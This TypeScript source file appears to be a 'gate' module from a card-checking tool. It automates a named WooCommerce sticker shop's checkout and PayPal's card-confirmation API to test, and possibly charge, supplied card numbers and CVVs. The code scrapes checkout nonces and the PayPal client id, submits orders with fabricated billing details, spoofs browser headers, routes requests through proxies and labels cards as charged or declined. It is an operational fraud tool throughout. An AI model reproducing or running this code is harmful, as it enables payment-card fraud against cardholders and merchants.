import { load } from "cheerio";
import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/paypal/responses";

const baseUrl = "https://authenticcourtney.com";
const productUrl = `${baseUrl}/product/california-sober-sticker-funny-weed-leaf-sobriety-decal-kiss-cut-vinyl/`;
const checkoutUrl = `${baseUrl}/checkout/`;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

type CheckoutData = {
  readonly nonce?: string;
  readonly clientId?: string;
  readonly fields: Record<string, string>;
};

function parseCheckout(html: string): CheckoutData {
  const $ = load(html);
  const fields: Record<string, string> = {};
  $("input[name], select[name], textarea[name]").each((_, el) => {
    const name = $(el).attr("name");
    if (!name) return;
    const type = ($(el).attr("type") ?? "").toLowerCase();
    if (type === "checkbox" || type === "radio") {
      if ($(el).attr("checked") !== undefined) fields[name] = $(el).val() as string;
      return;
    }
    const value = $(el).val();
    if (typeof value === "string") fields[name] = value;
  });
  const nonceValue = $('input[name="woocommerce-process-checkout-nonce"]').val();
  const nonce =
    typeof nonceValue === "string" && nonceValue
      ? nonceValue
      : html.match(/woocommerce-process-checkout-nonce["']?\s*[:=]\s*["']([a-zA-Z0-9]+)["']/)?.[1];
  const clientId = html.match(/client-id=(BAAs_[A-Za-z0-9_-]+)/)?.[1] ?? html.match(/(BAAs_[A-Za-z0-9_-]+)/)?.[1];
  return { nonce, clientId, fields };
}

let cachedClientId: string | undefined;
let cachedAccessToken: string | undefined;
let cachedAccessTokenExpiresAt = 0;

export const gate: GateModule = {
  command: "ppc",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const form = new FormData();
      form.append("attribute_sizes", '3" × 3"');
      form.append("attribute_types", "White");
      form.append("quantity", "1");
      form.append("add-to-cart", "12389");
      form.append("product_id", "12389");
      form.append("variation_id", "12391");

      const addResponse = await proxiedFetch(productUrl, {
        method: "POST",
        headers: browserHeaders({
          origin: baseUrl,
          referer: productUrl,
        }),
        body: form,
        redirect: "follow",
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();
      if (addResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const checkoutPromise = proxiedFetch(checkoutUrl, {
        headers: browserHeaders({
          referer: productUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });

      const checkoutResponse = await checkoutPromise;
      mergeCookies(jar, checkoutResponse.headers);
      const checkoutHtml = await checkoutResponse.text();
      if (checkoutResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const checkout = parseCheckout(checkoutHtml);
      const clientId = checkout.clientId ?? cachedClientId;
      if (!clientId) {
        return responses.error("PayPal client id not found");
      }
      cachedClientId = clientId;

      const refreshResponse = await proxiedFetch(
        `${baseUrl}/wc-api/PPCP_Paypal_Checkout_For_Woocommerce_Button_Manager/?ppcp_action=refresh_nonce&utm_nooverride=1`,
        {
          headers: browserHeaders({
            accept: "*/*",
            referer: checkoutUrl,
            cookie: cookieHeader(jar),
            "x-requested-with": "XMLHttpRequest",
          }),
        },
      );
      mergeCookies(jar, refreshResponse.headers);
      const refreshText = await refreshResponse.text();
      let refreshPayload: unknown;
      try {
        refreshPayload = JSON.parse(refreshText) as unknown;
      } catch {
        return responses.error("Invalid nonce response");
      }
      const refreshData =
        refreshPayload && typeof refreshPayload === "object"
          ? (refreshPayload as Record<string, unknown>).data
          : undefined;
      const nonce =
        refreshData && typeof refreshData === "object"
          ? (refreshData as Record<string, unknown>).woocommerce_process_checkout
          : undefined;
      if (typeof nonce !== "string" || !nonce) {
        return responses.error("Checkout nonce not found");
      }

      const orderBody = new URLSearchParams();
      for (const [key, value] of Object.entries(checkout.fields)) {
        if (
          key === "woocommerce-process-checkout-nonce" ||
          key === "payment_method" ||
          key === "wpg_ppcp_fastlane_token" ||
          key === "billing_first_name" ||
          key === "billing_last_name" ||
          key === "billing_email" ||
          key === "billing_phone" ||
          key === "billing_country" ||
          key === "billing_address_1" ||
          key === "billing_address_2" ||
          key === "billing_city" ||
          key === "billing_postcode" ||
          key === "billing_state" ||
          key === "billing_company" ||
          key === "shipping_first_name" ||
          key === "shipping_last_name" ||
          key === "shipping_company" ||
          key === "shipping_country" ||
          key === "shipping_address_1" ||
          key === "shipping_address_2" ||
          key === "shipping_city" ||
          key === "shipping_state" ||
          key === "shipping_postcode" ||
          key === "shipping_phone"
        ) {
          continue;
        }
        orderBody.set(key, value);
      }
      orderBody.set("billing_email", "darkcheck@indigobook.com");
      orderBody.set("billing_first_name", "royo");
      orderBody.set("billing_last_name", "almo");
      orderBody.set("billing_company", "");
      orderBody.set("billing_country", "US");
      orderBody.set("billing_address_1", "hdh dkjf");
      orderBody.set("billing_address_2", "");
      orderBody.set("billing_city", "enw york");
      orderBody.set("billing_state", "NY");
      orderBody.set("billing_postcode", "10081");
      orderBody.set("billing_phone", "+16000890771");
      orderBody.set("account_username", "");
      orderBody.set("shipping_first_name", "");
      orderBody.set("shipping_last_name", "");
      orderBody.set("shipping_company", "");
      orderBody.set("shipping_country", "US");
      orderBody.set("shipping_address_1", "");
      orderBody.set("shipping_address_2", "");
      orderBody.set("shipping_city", "");
      orderBody.set("shipping_state", "NV");
      orderBody.set("shipping_postcode", "");
      orderBody.set("shipping_phone", "");
      orderBody.set("order_comments", "");
      orderBody.set("shipping_method[0]", "printify_shipping_s");
      orderBody.set("payment_method", "wpg_paypal_checkout_cc");
      orderBody.set("wpg_ppcp_fastlane_token", "");
      orderBody.set("mailpoet_woocommerce_checkout_optin_present", "1");
      orderBody.set("woocommerce-process-checkout-nonce", nonce);
      orderBody.set("_wp_http_referer", "/?wc-ajax=update_order_review");

      const createOrderResponse = await proxiedFetch(
        `${baseUrl}/wc-api/PPCP_Paypal_Checkout_For_Woocommerce_Button_Manager/?ppcp_action=create_order&utm_nooverride=1&used=card&from=checkout`,
        {
          method: "POST",
          headers: browserHeaders({
            accept: "*/*",
            "content-type": "application/x-www-form-urlencoded",
            origin: baseUrl,
            referer: checkoutUrl,
            cookie: cookieHeader(jar),
            "x-requested-with": "XMLHttpRequest",
          }),
          body: orderBody.toString(),
        },
      );
      mergeCookies(jar, createOrderResponse.headers);
      const createOrderText = await createOrderResponse.text();
      let createOrderPayload: unknown;
      try {
        createOrderPayload = JSON.parse(createOrderText) as unknown;
      } catch {
        return responses.error("Invalid order response");
      }
      const paypalOrderId =
        createOrderPayload && typeof createOrderPayload === "object"
          ? (createOrderPayload as Record<string, unknown>).orderID
          : undefined;
      if (typeof paypalOrderId !== "string" || !paypalOrderId) {
        return classifyPayload(createOrderPayload);
      }

      let accessToken = cachedAccessToken;
      if (!accessToken || Date.now() >= cachedAccessTokenExpiresAt) {
        const tokenResponse = await proxiedFetch("https://www.paypal.com/v1/oauth2/token", {
          method: "POST",
          headers: {
            accept: "application/json",
            "accept-language": "en-US,en;q=0.9",
            authorization: `Basic ${Buffer.from(`${clientId}:`).toString("base64")}`,
            "content-type": "application/x-www-form-urlencoded",
            origin: "https://www.paypal.com",
            referer: "https://www.paypal.com/",
            "user-agent": userAgent,
          },
          body: "grant_type=client_credentials",
        });
        const tokenText = await tokenResponse.text();
        let tokenPayload: unknown;
        try {
          tokenPayload = JSON.parse(tokenText) as unknown;
        } catch {
          return responses.error("Invalid PayPal token response");
        }
        const tokenValue =
          tokenPayload && typeof tokenPayload === "object"
            ? (tokenPayload as Record<string, unknown>).access_token
            : undefined;
        if (typeof tokenValue !== "string" || !tokenValue) {
          return classifyPayload(tokenPayload);
        }
        accessToken = tokenValue;
        cachedAccessToken = tokenValue;
        const expiresIn =
          tokenPayload && typeof tokenPayload === "object"
            ? (tokenPayload as Record<string, unknown>).expires_in
            : undefined;
        cachedAccessTokenExpiresAt =
          Date.now() + (typeof expiresIn === "number" ? expiresIn * 1000 - 60000 : 300000);
      }

      const expiry = `${card.year}-${String(card.month).padStart(2, "0")}`;
      const confirmResponse = await proxiedFetch(
        `https://www.paypal.com/v2/checkout/orders/${paypalOrderId}/confirm-payment-source`,
        {
          method: "POST",
          headers: {
            accept: "application/json",
            "accept-language": "en-US,en;q=0.9",
            authorization: `Bearer ${accessToken}`,
            "content-type": "application/json",
            origin: "https://www.paypal.com",
            pragma: "no-cache",
            prefer: "return=representation",
            referer: "https://www.paypal.com/",
            "user-agent": userAgent,
          },
          body: JSON.stringify({
            payment_source: {
              card: {
                number: card.number,
                security_code: card.cvv,
                expiry,
              },
            },
          }),
        },
      );
      const confirmText = await confirmResponse.text();
      let confirmPayload: unknown;
      try {
        confirmPayload = JSON.parse(confirmText) as unknown;
      } catch {
        return responses.error("Invalid PayPal confirm response");
      }

      const confirmStatus =
        confirmPayload && typeof confirmPayload === "object"
          ? (confirmPayload as Record<string, unknown>).status
          : undefined;
      if (confirmStatus !== "APPROVED") {
        return classifyPayload(confirmPayload);
      }

      const captureResponse = await proxiedFetch(
        `${baseUrl}/wc-api/PPCP_Paypal_Checkout_For_Woocommerce_Button_Manager/?ppcp_action=cc_capture&utm_nooverride=1&paypal_order_id=${paypalOrderId}&woocommerce-process-checkout-nonce=${nonce}`,
        {
          method: "POST",
          headers: browserHeaders({
            accept: "*/*",
            origin: baseUrl,
            referer: checkoutUrl,
            cookie: cookieHeader(jar),
            "x-requested-with": "XMLHttpRequest",
          }),
          body: "",
        },
      );
      mergeCookies(jar, captureResponse.headers);
      const captureText = await captureResponse.text();
      let capturePayload: unknown;
      try {
        capturePayload = JSON.parse(captureText) as unknown;
      } catch {
        return responses.error("Invalid capture response");
      }

      const captureData =
        capturePayload && typeof capturePayload === "object"
          ? (capturePayload as Record<string, unknown>).data
          : undefined;
      const captureResult =
        captureData && typeof captureData === "object"
          ? (captureData as Record<string, unknown>).result
          : undefined;
      if (captureResult === "success") {
        return responses.charged();
      }
      if (captureResult === "failure") {
        const checkoutPageResponse = await proxiedFetch(checkoutUrl, {
          headers: browserHeaders({
            referer: checkoutUrl,
            cookie: cookieHeader(jar),
            "upgrade-insecure-requests": "1",
          }),
          redirect: "follow",
        });
        mergeCookies(jar, checkoutPageResponse.headers);
        const checkoutPageHtml = await checkoutPageResponse.text();
        const $ = load(checkoutPageHtml);
        const notices = $(".woocommerce-error li")
          .map((_, el) => $(el).text().trim())
          .get()
          .join(" ");
        if (notices) {
          return classifyPayload(notices);
        }
        return classifyPayload(capturePayload);
      }
      return classifyPayload(capturePayload);
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
